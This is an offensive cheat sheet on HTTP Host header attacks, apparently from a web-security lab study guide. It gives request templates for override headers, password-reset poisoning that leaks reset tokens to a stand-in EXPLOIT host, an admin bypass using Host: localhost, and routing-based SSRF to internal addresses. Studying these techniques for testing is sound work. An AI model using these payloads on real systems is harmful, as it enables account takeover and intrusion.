# Host Header Attacks

[← Back to index](../README.md) · Stage 1 (non-interactive foothold)

Apps often trust the Host header to build links or route — which lets you poison password-reset emails, bypass access controls, or reach internal systems.

> **The one rule:** First establish that the app actually *uses* your Host value (a link, a redirect, a routing decision). Only then does changing it matter. If a flat Host change is rejected, reach for the override headers.

## Decision tree

```mermaid
flowchart TD
  A["Change the Host header"] --> B{"Accepted / reflected?"}
  B -->|rejected| O["Try override headers"]
  O --> B
  B -->|yes| C{"Where is it used?"}
  C -->|in reset email link| PR["Password reset poisoning"]
  C -->|in an access check| AB["Auth bypass (Host: localhost)"]
  C -->|in server-side routing| SS["Routing-based SSRF"]
  PR --> WIN["Account / internal access"]
  AB --> WIN
  SS --> WIN
```

## 1. Test the trust

```http
Host: EXPLOIT
# if rejected, override headers the back-end may trust:
X-Forwarded-Host: EXPLOIT
X-Host: EXPLOIT
# duplicate Host / absolute-URL request line / line-wrapping
```

## 2. Password reset poisoning

```http
POST /forgot-password
Host: EXPLOIT
...
username=carlos
# reset link -> https://EXPLOIT/reset?token=... ; read it from your access log
```

## 3. Authentication / access bypass

```http
GET /admin
Host: localhost          # app grants admin to "internal"-looking requests
```

## 4. Routing-based SSRF

```http
Host: 192.168.0.1
Host: ID.COLLAB          # confirm routing reaches you
GET https://192.168.0.1/admin HTTP/1.1   # absolute URL in the request line
```

## Troubleshooting

- **Host change rejected** → `X-Forwarded-Host`/`X-Host`, duplicate Host, absolute request-line URL, line-wrapping.
- **Reflected but no reset link** → confirm the reset flow emails a link built from Host; check your exploit-server log.
- **Auth bypass ignored** → try exact internal hostnames (localhost, 127.0.0.1, an intranet name).
- **No routing change** → combine with Collaborator to see if the front-end connects out based on Host.
- **Caching interferes** → Host-based poisoning can also feed [web cache poisoning](web-cache-poisoning.md).
